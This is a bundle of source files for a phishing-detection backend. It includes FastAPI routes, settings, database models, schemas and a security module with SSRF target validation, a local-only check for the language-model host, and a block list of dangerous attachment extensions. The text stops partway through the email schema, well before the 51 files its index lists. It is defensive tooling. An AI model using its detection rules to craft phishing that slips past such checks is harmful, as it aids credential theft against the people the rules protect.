# LookAlike Backend — Complete Source Bundle

Total files included: **51**

## File Index

1. `.env.example`
2. `Dockerfile`
3. `README.md`
4. `app/__init__.py`
5. `app/api/__init__.py`
6. `app/api/dependencies.py`
7. `app/api/routes/__init__.py`
8. `app/api/routes/health.py`
9. `app/api/routes/investigate.py`
10. `app/api/routes/triage.py`
11. `app/core/__init__.py`
12. `app/core/config.py`
13. `app/core/logging.py`
14. `app/core/security.py`
15. `app/db/__init__.py`
16. `app/db/database.py`
17. `app/db/models.py`
18. `app/main.py`
19. `app/schemas/__init__.py`
20. `app/schemas/common.py`
21. `app/schemas/domain.py`
22. `app/schemas/email.py`
23. `app/schemas/fusion.py`
24. `app/schemas/investigation.py`
25. `app/schemas/nlp.py`
26. `app/schemas/story.py`
27. `app/schemas/vision.py`
28. `app/schemas/web.py`
29. `app/services/__init__.py`
30. `app/services/auth_dns.py`
31. `app/services/domain_analyzer.py`
32. `app/services/email_forensics.py`
33. `app/services/nlp_engine.py`
34. `app/services/pipeline.py`
35. `app/services/slm_story.py`
36. `app/services/stix_exporter.py`
37. `app/services/threat_fusion.py`
38. `app/services/vision_engine.py`
39. `app/services/web_sandbox.py`
40. `data/brands_registry.json`
41. `docker-compose.yml`
42. `pyproject.toml`
43. `requirements.txt`
44. `scripts/evaluate.py`
45. `tests/conftest.py`
46. `tests/test_api_integration.py`
47. `tests/test_domain_and_auth.py`
48. `tests/test_email_forensics.py`
49. `tests/test_fusion_and_story.py`
50. `tests/test_nlp_engine.py`
51. `tests/test_web_and_vision.py`

---

## `.env.example`

```dotenv
# LookAlike Backend Configuration (v1.1)
APP_NAME=LookAlike Phishing Detection Engine
APP_ENV=development
LOG_LEVEL=INFO

# Database (SQLite local default; switch to postgresql+asyncpg://... in Docker)
DATABASE_URL=sqlite+aiosqlite:///./storage/lookalike.db
SCREENSHOT_CACHE_DIR=./storage/screenshots

# Strict Enterprise Privacy: ONLY local Ollama/llama.cpp hosts allowed
SLM_ENABLED=true
OLLAMA_BASE_URL=http://localhost:11434
OLLAMA_MODEL=qwen2.5:3b
SLM_TIMEOUT_SECONDS=1.5

# DNS & Web Sandbox Controls
DNS_LOOKUP_ENABLED=true
DNS_TIMEOUT_SECONDS=1.0
PLAYWRIGHT_ENABLED=true
WEB_CAPTURE_TIMEOUT_MS=1800
ALLOW_PRIVATE_NETWORK_TARGETS=false

# Optional Local ONNX Model Paths
NLP_ONNX_MODEL_PATH=
NLP_TOKENIZER_PATH=
VISION_ONNX_MODEL_PATH=
```

---

## `Dockerfile`

```dockerfile
FROM python:3.12-slim

ENV PYTHONDONTWRITEBYTECODE=1 \
    PYTHONUNBUFFERED=1 \
    PIP_NO_CACHE_DIR=1

WORKDIR /app

RUN apt-get update && apt-get install -y --no-install-recommends \
    build-essential \
    curl \
    && rm -rf /var/lib/apt/lists/*

COPY requirements.txt .
RUN pip install -r requirements.txt && pip install asyncpg

COPY . .

RUN mkdir -p /app/storage/screenshots

EXPOSE 8000

CMD ["uvicorn", "app.main:app", "--host", "0.0.0.0", "--port", "8000", "--workers", "2"]
```

---

## `README.md`

```markdown
# LookAlike Backend (Project 21)

Privacy-preserving multimodal AI brand spoofing & credential-harvesting phishing detection engine built with **FastAPI**, **Async SQLAlchemy**, **Playwright Sandbox**, **ONNX/Local NLP & Vision**, and **Local Ollama SLM (`Qwen2.5-3B-Instruct`)**.

## Implemented Modules (Synopsis v1.1)

1. **Email Forensics (`app/services/email_forensics.py`)**: RFC 5322 `.eml` parsing, display-name spoofing, `Reply-To` / `Return-Path` mismatch, `Received` routing hops, anchor-text-to-`href` mismatch detection, and out-of-scope executable attachment flagging (`.exe`, `.scr`, `.vbs`, etc.) without detonation.
2. **SPF / DKIM / DMARC & DNS Verifier (`app/services/auth_dns.py`)**: Evaluates `Authentication-Results` and `Received-SPF`, performs bounded async DNS TXT lookups, and explicitly assigns `Undefined` when headers/DNS are absent.
3. **Sender, Domain & Email-to-URL Analyzer (`app/services/domain_analyzer.py`)**: Offline-safe `tldextract`, Damerau-Levenshtein & combosquatting brand detection, Unicode homoglyph & Punycode (`xn--`) detection, subdomain entropy analysis, and Email-to-URL consistency checks.
4. **NLP Social Engineering Classifier (`app/services/nlp_engine.py`)**: Supports local ONNX `DeBERTa-v3-small`/`DistilBERT` weights with a sub-10ms calibrated multi-vector classifier (`urgency`, `coercion`, `credential_prompt`, `financial_prompt`).
5. **Safe Observable Web Sandbox & Credential-Flow Inspector (`app/services/web_sandbox.py`)**: SSRF-protected Playwright headless Chromium capture + BeautifulSoup DOM `<form action>` cross-domain credential exfiltration inspector.
6. **Computer Vision Engine (`app/services/vision_engine.py`)**: Supports local `YOLOv8-Nano` ONNX weights with a Pillow/NumPy visual brand & login-UI detector fallback, plus bounding-box overlay rendering.
7. **Multimodal Threat Fusion (`app/services/threat_fusion.py`)**: Normalized `0–100` scoring with cross-modal corroboration bonus, radar metrics, and an **Evidence Confidence Boundary** that never treats missing/`Undefined` signals as proof of legitimacy.
8. **Local SLM Attack Story & Evidence Graph (`app/services/slm_story.py`)**: Enforces local-only Ollama endpoints (`localhost`/`slm-runtime`), generating a 7-stage Attack Story and Evidence Graph with deterministic grounded fallback.
9. **SOC Triage API & STIX 2.1 Export (`app/api/routes/`)**: FastAPI REST endpoints for investigation, queue management, ground-truth verdict logging, bounding-box screenshot serving, and STIX 2.1 / JSON export.

## Quickstart

```bash
python3 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt
uvicorn app.main:app --reload
```

Run tests:
```bash
pytest -v
```
```

---

## `app/__init__.py`

```python
"""LookAlike Multimodal AI Phishing Detection Backend (Project 21)."""

__version__ = "1.1.0"
```

---

## `app/api/__init__.py`

```python
"""FastAPI router package."""
```

---

## `app/api/dependencies.py`

```python
from __future__ import annotations

from app.db.database import get_db_session

__all__ = ["get_db_session"]
```

---

## `app/api/routes/__init__.py`

```python
"""API route modules."""
```

---

## `app/api/routes/health.py`

```python
from __future__ import annotations

import importlib.util

import httpx
from fastapi import APIRouter

from app.core.config import get_settings
from app.services.nlp_engine import get_nlp_engine
from app.services.vision_engine import get_vision_engine

router = APIRouter(tags=["System & Capabilities"])


@router.get("/health")
async def health_check() -> dict[str, str]:
    settings = get_settings()
    return {
        "status": "ok",
        "service": settings.app_name,
        "version": settings.app_version,
    }


@router.get("/api/v1/capabilities")
async def runtime_capabilities() -> dict[str, object]:
    """Report active ML/Sandbox/SLM backends and privacy boundary settings."""
    settings = get_settings()
    playwright_installed = importlib.util.find_spec("playwright") is not None
    onnx_installed = importlib.util.find_spec("onnxruntime") is not None

    ollama_reachable = False
    if settings.slm_enabled:
        try:
            async with httpx.AsyncClient(timeout=0.5) as client:
                resp = await client.get(f"{settings.ollama_base_url.rstrip('/')}/api/tags")
                ollama_reachable = resp.status_code == 200
        except Exception:
            ollama_reachable = False

    nlp = get_nlp_engine()
    vision = get_vision_engine()

    return {
        "privacy_local_slm_only": settings.enforce_local_slm_only,
        "ollama_base_url": settings.ollama_base_url,
        "ollama_model": settings.ollama_model,
        "ollama_reachable": ollama_reachable,
        "playwright_installed": playwright_installed,
        "playwright_enabled": settings.playwright_enabled,
        "onnxruntime_installed": onnx_installed,
        "nlp_backend": nlp._backend_name,
        "vision_backend": vision._backend_name,
        "dns_lookup_enabled": settings.dns_lookup_enabled,
        "latency_budgets_ms": {
            "email": settings.email_latency_budget_ms,
            "webpage_vision": settings.vision_latency_budget_ms,
            "total_multimodal": settings.total_latency_budget_ms,
        },
    }
```

---

## `app/api/routes/investigate.py`

```python
from __future__ import annotations

from fastapi import APIRouter, Depends, File, Form, HTTPException, UploadFile
from sqlalchemy.ext.asyncio import AsyncSession

from app.api.dependencies import get_db_session
from app.core.security import SecurityPolicyError
from app.schemas.investigation import InvestigationJsonRequest, InvestigationReport
from app.services.pipeline import run_investigation_pipeline

router = APIRouter(prefix="/api/v1", tags=["Phishing Investigation"])


@router.post("/analyze", response_model=InvestigationReport)
async def analyze_json(
    payload: InvestigationJsonRequest,
    db: AsyncSession = Depends(get_db_session),
) -> InvestigationReport:
    """Analyze suspicious email text, URL, HTML DOM, and/or base64 screenshot via JSON."""
    try:
        return await run_investigation_pipeline(
            db=db,
            raw_eml_bytes=payload.raw_eml.encode("utf-8") if payload.raw_eml else None,
            target_url=payload.target_url,
            html_content=payload.html_content,
            screenshot_base64=payload.screenshot_base64,
            analyst_notes=payload.analyst_notes,
            enable_live_dns=payload.enable_live_dns,
            enable_web_sandbox=payload.enable_web_sandbox,
            enable_slm=payload.enable_slm,
        )
    except (ValueError, SecurityPolicyError) as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc


@router.post("/analyze/multipart", response_model=InvestigationReport)
async def analyze_multipart(
    eml_file: UploadFile | None = File(default=None, description="Raw .eml file upload"),
    screenshot_file: UploadFile | None = File(default=None, description="Webpage screenshot (PNG/JPEG/WebP)"),
    target_url: str | None = Form(default=None),
    html_content: str | None = Form(default=None),
    analyst_notes: str | None = Form(default=None),
    enable_live_dns: bool = Form(default=True),
    enable_web_sandbox: bool = Form(default=True),
    enable_slm: bool = Form(default=True),
    db: AsyncSession = Depends(get_db_session),
) -> InvestigationReport:
    """Multipart endpoint for Streamlit file uploads (.eml + screenshot + optional URL/HTML)."""
    try:
        eml_bytes = await eml_file.read() if eml_file else None
        shot_bytes = await screenshot_file.read() if screenshot_file else None
        return await run_investigation_pipeline(
            db=db,
            raw_eml_bytes=eml_bytes,
            target_url=target_url,
            html_content=html_content,
            screenshot_bytes=shot_bytes,
            analyst_notes=analyst_notes,
            enable_live_dns=enable_live_dns,
            enable_web_sandbox=enable_web_sandbox,
            enable_slm=enable_slm,
        )
    except (ValueError, SecurityPolicyError) as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
```

---

## `app/api/routes/triage.py`

```python
from __future__ import annotations

import json
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Literal

from fastapi import APIRouter, Depends, HTTPException, Query
from fastapi.responses import FileResponse, JSONResponse
from sqlalchemy import desc, func, select
from sqlalchemy.ext.asyncio import AsyncSession

from app.api.dependencies import get_db_session
from app.core.config import get_settings
from app.db.models import AnalystFeedbackLog, InvestigationRecord
from app.schemas.common import AnalystVerdict, JourneyType
from app.schemas.investigation import (
    InvestigationReport,
    InvestigationSummary,
    VerdictUpdateRequest,
    VerdictUpdateResponse,
)
from app.services.stix_exporter import export_stix_bundle

router = APIRouter(prefix="/api/v1/investigations", tags=["SOC Triage & Audit"])


@router.get("", response_model=list[InvestigationSummary])
async def list_investigations(
    severity: str | None = Query(default=None),
    verdict: AnalystVerdict | None = Query(default=None),
    limit: int = Query(default=50, ge=1, le=200),
    offset: int = Query(default=0, ge=0),
    db: AsyncSession = Depends(get_db_session),
) -> list[InvestigationSummary]:
    """List investigations for the Streamlit SOC triage queue."""
    stmt = select(InvestigationRecord).order_by(desc(InvestigationRecord.created_at)).offset(offset).limit(limit)
    if severity:
        stmt = stmt.where(InvestigationRecord.severity == severity.upper())
    if verdict:
        stmt = stmt.where(InvestigationRecord.verdict == verdict.value)

    rows = (await db.execute(stmt)).scalars().all()
    return [
        InvestigationSummary(
            investigation_id=r.id,
            created_at=r.created_at,
            journey_type=JourneyType(r.journey_type),
            threat_score=r.threat_score,
            severity=r.severity,
            primary_classification=r.primary_classification,
            subject_or_target=r.subject_or_target,
            verdict=AnalystVerdict(r.verdict),
            total_latency_ms=r.total_latency_ms,
        )
        for r in rows
    ]


@router.get("/stats")
async def triage_statistics(db: AsyncSession = Depends(get_db_session)) -> dict[str, Any]:
    """Aggregate SOC triage metrics for dashboard KPIs."""
    total = (await db.execute(select(func.count(InvestigationRecord.id)))).scalar_one()
    avg_lat = (await db.execute(select(func.avg(InvestigationRecord.total_latency_ms)))).scalar_one()
    sev_rows = (
        await db.execute(
            select(InvestigationRecord.severity, func.count(InvestigationRecord.id)).group_by(
                InvestigationRecord.severity
            )
        )
    ).all()
    verdict_rows = (
        await db.execute(
            select(InvestigationRecord.verdict, func.count(InvestigationRecord.id)).group_by(
                InvestigationRecord.verdict
            )
        )
    ).all()
    return {
        "total_investigations": total,
        "average_latency_ms": round(float(avg_lat or 0.0), 2),
        "by_severity": {k: v for k, v in sev_rows},
        "by_verdict": {k: v for k, v in verdict_rows},
    }


@router.get("/{investigation_id}", response_model=InvestigationReport)
async def get_investigation(
    investigation_id: str,
    db: AsyncSession = Depends(get_db_session),
) -> InvestigationReport:
    record = await db.get(InvestigationRecord, investigation_id)
    if not record:
        raise HTTPException(status_code=404, detail=f"Investigation {investigation_id!r} not found.")
    report = InvestigationReport.model_validate_json(record.report_json)
    report.verdict = AnalystVerdict(record.verdict)
    report.analyst_notes = record.analyst_notes
    return report


@router.patch("/{investigation_id}/verdict", response_model=VerdictUpdateResponse)
async def update_analyst_verdict(
    investigation_id: str,
    payload: VerdictUpdateRequest,
    db: AsyncSession = Depends(get_db_session),
) -> VerdictUpdateResponse:
    """Record analyst ground-truth verdict (Confirmed Phishing / Benign FP) in audit log."""
    record = await db.get(InvestigationRecord, investigation_id)
    if not record:
        raise HTTPException(status_code=404, detail=f"Investigation {investigation_id!r} not found.")

    prev_verdict = record.verdict
    now = datetime.now(timezone.utc)
    record.verdict = payload.verdict.value
    if payload.analyst_notes is not None:
        record.analyst_notes = payload.analyst_notes
    record.updated_at = now

    feedback = AnalystFeedbackLog(
        investigation_id=investigation_id,
        previous_verdict=prev_verdict,
        new_verdict=payload.verdict.value,
        analyst_id=payload.analyst_id or "soc-analyst",
        notes=payload.analyst_notes,
        recorded_at=now,
    )
    db.add(feedback)
    await db.commit()

    return VerdictUpdateResponse(
        investigation_id=investigation_id,
        verdict=payload.verdict,
        analyst_notes=record.analyst_notes,
        updated_at=now,
    )


@router.get("/{investigation_id}/export")
async def export_investigation(
    investigation_id: str,
    format: Literal["json", "stix"] = Query(default="stix"),
    db: AsyncSession = Depends(get_db_session),
) -> JSONResponse:
    """Export incident report as STIX 2.1 bundle or full LookAlike forensic JSON."""
    record = await db.get(InvestigationRecord, investigation_id)
    if not record:
        raise HTTPException(status_code=404, detail=f"Investigation {investigation_id!r} not found.")

    report = InvestigationReport.model_validate_json(record.report_json)
    report.verdict = AnalystVerdict(record.verdict)
    report.analyst_notes = record.analyst_notes

    if format == "stix":
        return JSONResponse(content=export_stix_bundle(report))
    return JSONResponse(content=json.loads(report.model_dump_json()))


@router.get("/{investigation_id}/screenshot")
async def get_investigation_screenshot(
    investigation_id: str,
    annotated: bool = Query(default=True, description="Return bounding-box annotated overlay if available"),
    db: AsyncSession = Depends(get_db_session),
) -> FileResponse:
    """Serve raw or bounding-box annotated webpage screenshot from sandboxed cache."""
    record = await db.get(InvestigationRecord, investigation_id)
    if not record:
        raise HTTPException(status_code=404, detail=f"Investigation {investigation_id!r} not found.")

    target_id = record.annotated_screenshot_id if annotated and record.annotated_screenshot_id else record.screenshot_id
    if not target_id:
        raise HTTPException(status_code=404, detail="No screenshot captured for this investigation.")

    settings = get_settings()
    safe_name = Path(target_id).name
    path = settings.resolved_screenshot_dir() / f"{safe_name}.png"
    if not path.exists():
        raise HTTPException(status_code=404, detail="Screenshot file missing from cache.")
    return FileResponse(path, media_type="image/png", filename=f"{investigation_id}_{'annotated' if annotated else 'raw'}.png")
```

---

## `app/core/__init__.py`

```python
"""Core infrastructure utilities: configuration, logging, and privacy/SSRF security."""
```

---

## `app/core/config.py`

```python
from __future__ import annotations

from functools import lru_cache
from pathlib import Path
from typing import Literal

from pydantic import Field
from pydantic_settings import BaseSettings, SettingsConfigDict


class Settings(BaseSettings):
    """Application settings enforcing local-only privacy and latency budgets."""

    model_config = SettingsConfigDict(
        env_file=".env",
        env_file_encoding="utf-8",
        extra="ignore",
    )

    app_name: str = "LookAlike Phishing Detection Engine"
    app_version: str = "1.1.0"
    app_env: Literal["development", "staging", "production", "test"] = "development"
    log_level: str = "INFO"

    # Storage & Database
    base_dir: Path = Field(default_factory=lambda: Path(__file__).resolve().parents[2])
    database_url: str = "sqlite+aiosqlite:///./storage/lookalike.db"
    screenshot_cache_dir: Path = Path("./storage/screenshots")
    brands_registry_path: Path = Path("./data/brands_registry.json")

    # Privacy-Preserving Local SLM (Ollama / llama.cpp only)
    slm_enabled: bool = True
    ollama_base_url: str = "http://localhost:11434"
    ollama_model: str = "qwen2.5:3b"
    slm_timeout_seconds: float = 1.5
    enforce_local_slm_only: bool = True

    # DNS & Web Sandbox
    dns_lookup_enabled: bool = True
    dns_timeout_seconds: float = 1.0
    playwright_enabled: bool = True
    web_capture_timeout_ms: int = 1800
    allow_private_network_targets: bool = False

    # Optional ONNX / Transformer / YOLO weights
    nlp_onnx_model_path: str | None = None
    nlp_tokenizer_path: str | None = None
    vision_onnx_model_path: str | None = None

    # Latency budgets (ms) per Synopsis Section 2.4 & Section 4
    total_latency_budget_ms: float = 3500.0
    email_latency_budget_ms: float = 2000.0
    vision_latency_budget_ms: float = 2500.0

    # Limits
    max_eml_bytes: int = 10 * 1024 * 1024  # 10 MB
    max_image_bytes: int = 10 * 1024 * 1024  # 10 MB
    max_redirect_hops: int = 10

    def resolved_screenshot_dir(self) -> Path:
        path = self.screenshot_cache_dir
        if not path.is_absolute():
            path = self.base_dir / path
        path.mkdir(parents=True, exist_ok=True)
        return path

    def resolved_brands_path(self) -> Path:
        path = self.brands_registry_path
        if not path.is_absolute():
            path = self.base_dir / path
        return path

    def resolved_database_url(self) -> str:
        if self.database_url.startswith("sqlite+aiosqlite:///./"):
            rel = self.database_url.removeprefix("sqlite+aiosqlite:///./")
            abs_db = (self.base_dir / rel).resolve()
            abs_db.parent.mkdir(parents=True, exist_ok=True)
            return f"sqlite+aiosqlite:///{abs_db}"
        return self.database_url


@lru_cache(maxsize=1)
def get_settings() -> Settings:
    return Settings()
```

---

## `app/core/logging.py`

```python
from __future__ import annotations

import logging
import time
from contextlib import contextmanager
from typing import Iterator


def configure_logging(level: str = "INFO") -> None:
    logging.basicConfig(
        level=getattr(logging, level.upper(), logging.INFO),
        format="%(asctime)s | %(levelname)-8s | %(name)s | %(message)s",
    )


def get_logger(name: str) -> logging.Logger:
    return logging.getLogger(name)


@contextmanager
def measure_latency_ms() -> Iterator[dict[str, float]]:
    """Context manager recording elapsed wall-clock milliseconds."""
    bucket = {"ms": 0.0}
    start = time.perf_counter()
    try:
        yield bucket
    finally:
        bucket["ms"] = round((time.perf_counter() - start) * 1000.0, 2)
```

---

## `app/core/security.py`

```python
from __future__ import annotations

import ipaddress
import socket
from urllib.parse import urlparse


class SecurityPolicyError(ValueError):
    """Raised when an input or configuration violates sandbox/privacy policy."""


LOCAL_SLM_HOSTS = {"localhost", "127.0.0.1", "::1", "slm-runtime", "ollama"}


def validate_local_slm_url(url: str, enforce_local: bool = True) -> str:
    """Enforce strict enterprise privacy: SLM endpoint must never be a public cloud LLM."""
    parsed = urlparse(url)
    if parsed.scheme not in {"http", "https"} or not parsed.hostname:
        raise SecurityPolicyError(f"Invalid SLM URL: {url!r}")
    host = parsed.hostname.lower()
    if enforce_local:
        if host in LOCAL_SLM_HOSTS:
            return url
        try:
            ip = ipaddress.ip_address(host)
            if ip.is_loopback or ip.is_private:
                return url
        except ValueError:
            pass
        raise SecurityPolicyError(
            f"Privacy violation blocked: SLM host {host!r} is not a local/private runtime."
        )
    return url


def is_private_or_reserved_ip(ip_str: str) -> bool:
    try:
        ip = ipaddress.ip_address(ip_str)
    except ValueError:
        return True
    return (
        ip.is_private
        or ip.is_loopback
        or ip.is_link_local
        or ip.is_multicast
        or ip.is_reserved
        or ip.is_unspecified
    )


def validate_target_url(url: str, allow_private: bool = False) -> str:
    """Validate URL scheme and guard against SSRF into internal/loopback networks."""
    if not url or not isinstance(url, str):
        raise SecurityPolicyError("URL must be a non-empty string.")
    cleaned = url.strip()
    parsed = urlparse(cleaned)
    if parsed.scheme.lower() not in {"http", "https"}:
        raise SecurityPolicyError(f"Unsupported URL scheme: {parsed.scheme!r}. Only http/https allowed.")
    if not parsed.hostname:
        raise SecurityPolicyError("URL is missing a hostname.")

    host = parsed.hostname.lower()
    if not allow_private:
        if host in {"localhost", "localhost.localdomain"} or host.endswith(".local"):
            raise SecurityPolicyError(f"Blocked SSRF target hostname: {host!r}")
        try:
            ip = ipaddress.ip_address(host)
            if is_private_or_reserved_ip(str(ip)):
                raise SecurityPolicyError(f"Blocked private/reserved IP target: {host!r}")
        except ValueError:
            # Hostname rather than literal IP; resolve defensively if possible without failing offline
            try:
                infos = socket.getaddrinfo(host, None, type=socket.SOCK_STREAM)
                for info in infos:
                    resolved_ip = info[4][0]
                    if is_private_or_reserved_ip(resolved_ip):
                        raise SecurityPolicyError(
                            f"Blocked SSRF target {host!r} resolving to private IP {resolved_ip}"
                        )
            except socket.gaierror:
                # Offline or non-existent domain: allow downstream static/lexical analysis
                pass

    return cleaned


DANGEROUS_EXECUTABLE_EXTENSIONS = {
    ".exe", ".scr", ".vbs", ".vbe", ".js", ".jse", ".wsf", ".wsh",
    ".bat", ".cmd", ".ps1", ".psm1", ".msi", ".msp", ".hta", ".cpl",
    ".dll", ".sys", ".jar", ".lnk", ".iso", ".img",
}
```

---

## `app/db/__init__.py`

```python
"""Database engine, ORM models, and repository helpers."""
```

---

## `app/db/database.py`

```python
from __future__ import annotations

from collections.abc import AsyncIterator

from sqlalchemy.ext.asyncio import AsyncEngine, AsyncSession, async_sessionmaker, create_async_engine
from sqlalchemy.orm import DeclarativeBase

from app.core.config import get_settings


class Base(DeclarativeBase):
    pass


_engine: AsyncEngine | None = None
_session_factory: async_sessionmaker[AsyncSession] | None = None


def get_engine() -> AsyncEngine:
    global _engine
    if _engine is None:
        settings = get_settings()
        db_url = settings.resolved_database_url()
        _engine = create_async_engine(db_url, echo=False, future=True)
    return _engine


def get_session_factory() -> async_sessionmaker[AsyncSession]:
    global _session_factory
    if _session_factory is None:
        _session_factory = async_sessionmaker(get_engine(), expire_on_commit=False, class_=AsyncSession)
    return _session_factory


async def init_db() -> None:
    from app.db import models  # noqa: F401

    engine = get_engine()
    async with engine.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)


async def get_db_session() -> AsyncIterator[AsyncSession]:
    factory = get_session_factory()
    async with factory() as session:
        yield session


def reset_db_engine() -> None:
    """Test helper to reset cached engine when DATABASE_URL changes."""
    global _engine, _session_factory
    _engine = None
    _session_factory = None
```

---

## `app/db/models.py`

```python
from __future__ import annotations

from datetime import datetime, timezone

from sqlalchemy import DateTime, Float, Integer, String, Text
from sqlalchemy.orm import Mapped, mapped_column

from app.db.database import Base


class InvestigationRecord(Base):
    __tablename__ = "investigations"

    id: Mapped[str] = mapped_column(String(64), primary_key=True)
    created_at: Mapped[datetime] = mapped_column(
        DateTime(timezone=True), default=lambda: datetime.now(timezone.utc), index=True
    )
    updated_at: Mapped[datetime] = mapped_column(
        DateTime(timezone=True),
        default=lambda: datetime.now(timezone.utc),
        onupdate=lambda: datetime.now(timezone.utc),
    )
    journey_type: Mapped[str] = mapped_column(String(64))
    threat_score: Mapped[int] = mapped_column(Integer, index=True)
    severity: Mapped[str] = mapped_column(String(32), index=True)
    primary_classification: Mapped[str] = mapped_column(String(128))
    subject_or_target: Mapped[str] = mapped_column(String(512))
    verdict: Mapped[str] = mapped_column(String(32), default="PENDING_TRIAGE", index=True)
    analyst_notes: Mapped[str | None] = mapped_column(Text, nullable=True)
    total_latency_ms: Mapped[float] = mapped_column(Float)
    screenshot_id: Mapped[str | None] = mapped_column(String(128), nullable=True)
    annotated_screenshot_id: Mapped[str | None] = mapped_column(String(128), nullable=True)
    report_json: Mapped[str] = mapped_column(Text)


class AnalystFeedbackLog(Base):
    __tablename__ = "analyst_feedback_logs"

    id: Mapped[int] = mapped_column(Integer, primary_key=True, autoincrement=True)
    investigation_id: Mapped[str] = mapped_column(String(64), index=True)
    previous_verdict: Mapped[str] = mapped_column(String(32))
    new_verdict: Mapped[str] = mapped_column(String(32))
    analyst_id: Mapped[str] = mapped_column(String(128), default="soc-analyst")
    notes: Mapped[str | None] = mapped_column(Text, nullable=True)
    recorded_at: Mapped[datetime] = mapped_column(
        DateTime(timezone=True), default=lambda: datetime.now(timezone.utc)
    )
```

---

## `app/main.py`

```python
from __future__ import annotations

from contextlib import asynccontextmanager

from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware

from app.api.routes.health import router as health_router
from app.api.routes.investigate import router as investigate_router
from app.api.routes.triage import router as triage_router
from app.core.config import get_settings
from app.core.logging import configure_logging
from app.db.database import init_db


@asynccontextmanager
async def lifespan(_: FastAPI):
    settings = get_settings()
    configure_logging(settings.log_level)
    settings.resolved_screenshot_dir()
    await init_db()
    yield


def create_app() -> FastAPI:
    settings = get_settings()
    app = FastAPI(
        title=settings.app_name,
        version=settings.app_version,
        description=(
            "Project 21 (LookAlike) — Privacy-preserving multimodal AI brand spoofing & "
            "credential-harvesting phishing detection backend."
        ),
        lifespan=lifespan,
    )

    app.add_middleware(
        CORSMiddleware,
        allow_origins=["*"],
        allow_credentials=False,
        allow_methods=["*"],
        allow_headers=["*"],
    )

    app.include_router(health_router)
    app.include_router(investigate_router)
    app.include_router(triage_router)
    return app


app = create_app()
```

---

## `app/schemas/__init__.py`

```python
"""Pydantic schemas for LookAlike multimodal phishing investigation."""
```

---

## `app/schemas/common.py`

```python
from __future__ import annotations

from enum import Enum


class SeverityLevel(str, Enum):
    BENIGN = "BENIGN"
    LOW = "LOW"
    MEDIUM = "MEDIUM"
    HIGH = "HIGH"
    CRITICAL = "CRITICAL"


class AuthStatus(str, Enum):
    PASS = "PASS"
    FAIL = "FAIL"
    SOFTFAIL = "SOFTFAIL"
    NEUTRAL = "NEUTRAL"
    NONE = "NONE"
    TEMPERROR = "TEMPERROR"
    PERMERROR = "PERMERROR"
    UNDEFINED = "Undefined"  # Synopsis Section 2.3 & Section 7: missing headers/DNS = Undefined


class SignalStatus(str, Enum):
    DETECTED = "DETECTED"
    CLEAN = "CLEAN"
    UNDEFINED = "UNDEFINED"
    SKIPPED = "SKIPPED"
    OUT_OF_SCOPE = "OUT_OF_SCOPE"


class AnalystVerdict(str, Enum):
    PENDING_TRIAGE = "PENDING_TRIAGE"
    CONFIRMED_PHISHING = "CONFIRMED_PHISHING"
    BENIGN_FP = "BENIGN_FP"
    ESCALATED = "ESCALATED"


class JourneyType(str, Enum):
    EMAIL = "EMAIL_INVESTIGATION"
    WEBPAGE = "WEBPAGE_BRAND_INVESTIGATION"
    MULTIMODAL = "COMPREHENSIVE_MULTIMODAL"
```

---

## `app/schemas/domain.py`

```python
from __future__ import annotations

from pydantic import BaseModel, Field


class TyposquatMatch(BaseModel):
    inspected_domain: str
    target_brand: str
    official_domain: str
    technique: str  # levenshtein | homoglyph | punycode | combosquat | exact_official
    edit_distance: int
    similarity_score: float = Field(ge=0.0, le=1.0)
    is_lookalike: bool


class DomainRecordDetail(BaseModel):
    url_or_domain: str
    host: str
    subdomain: str | None = None
    registered_domain: str
    tld: str | None = None
    subdomain_entropy: float = 0.0
    high_entropy_subdomain: bool = False
    is_ip_literal: bool = False
    has_punycode: bool = False
    has_homoglyph: bool = False
    has_at_obfuscation: bool = False
    risky_tld: bool = False
    dns_resolves: bool | None = None
    typosquat_match: TyposquatMatch | None = None
    domain_risk_score: float = Field(default=0.0, ge=0.0, le=1.0)
    flags: list[str] = Field(default_factory=list)


class EmailUrlConsistencyResult(BaseModel):
    evaluated: bool = False
    sender_domain: str | None = None
    sender_claimed_brand: str | None = None
    destination_domain: str | None = None
    anchor_text_mismatch_count: int = 0
    sender_to_url_domain_mismatch: bool = False
    brand_to_destination_mismatch: bool = False
    consistency_status: str = "UNDEFINED"  # CONSISTENT | MISMATCH_DETECTED | UNDEFINED
    findings: list[str] = Field(default_factory=list)


class DomainAnalysisResult(BaseModel):
    present: bool = False
    sender_domain_detail: DomainRecordDetail | None = None
    url_domains: list[DomainRecordDetail] = Field(default_factory=list)
    primary_target_domain: DomainRecordDetail | None = None
    email_url_consistency: EmailUrlConsistencyResult = Field(default_factory=EmailUrlConsistencyResult)
    max_domain_risk_score: float = Field(default=0.0, ge=0.0, le=1.0)
    flags: list[str] = Field(default_factory=list)
    latency_ms: float = 0.0
```

---

## `app/schemas/email.py`

```python
from __future__ import annotations

from pydantic import BaseModel, Field

from app.schemas.common import AuthStatus


class EmailAddressInfo(BaseModel):
    display_name: str | None = None
    address: str | None = None
    local_part: str | None = None
    domain: str | None = None
    registered_domain: str | None = None


class ReceivedHop(BaseModel):
    hop_index: int
    raw: str
    from_host: str | None = None
    by_host: str | None = None
    timestamp: str | None = None


class ExtractedLink(BaseModel):
    url: str
    anchor_text: str | None = None
    anchor_claimed_host: str | None = None
    url_host: str | None = None
    url_registered_domain: str | None = None
    anchor_href_mismatch: bool = False
    source: str = "body"  # html_anchor | plaintext | header


class AttachmentInfo(BaseModel):
    filename: str
    content_type: str
    size_bytes: int
    sha256: str
    is_executable_out_of_scope: bool = False


class AuthEvaluation(BaseModel):
    spf: AuthStatus = AuthStatus.UNDEFINED
    dkim: AuthStatus = AuthStatus.UNDEFINED
    dmarc: AuthStatus = AuthStatus.UNDEFINED
    spf_dns_record: str | None = None
    dmarc_dns_record: str | None = None
    dns_lookup_performed: bool = False
    dns_lookup_error: str | None = None
    header_auth_results_raw: list[str] = Field(default_factory=list)
    anomalies: list[str] = Field(default_factory=list)
    notes: list[str] = Field(default_factory=list)


class EmailForensicsResult(BaseModel):
    present: bool = False
    message_id: str | None = None
    subject: str | None = None
    date: str | None = None
    from_info: EmailAddressInfo = Field(default_factory=EmailAddressInfo)
    reply_to: EmailAddressInfo = Field(default_factory=EmailAddressInfo)
    return_path: EmailAddressInfo = Field(default_factory=EmailAddressInfo)
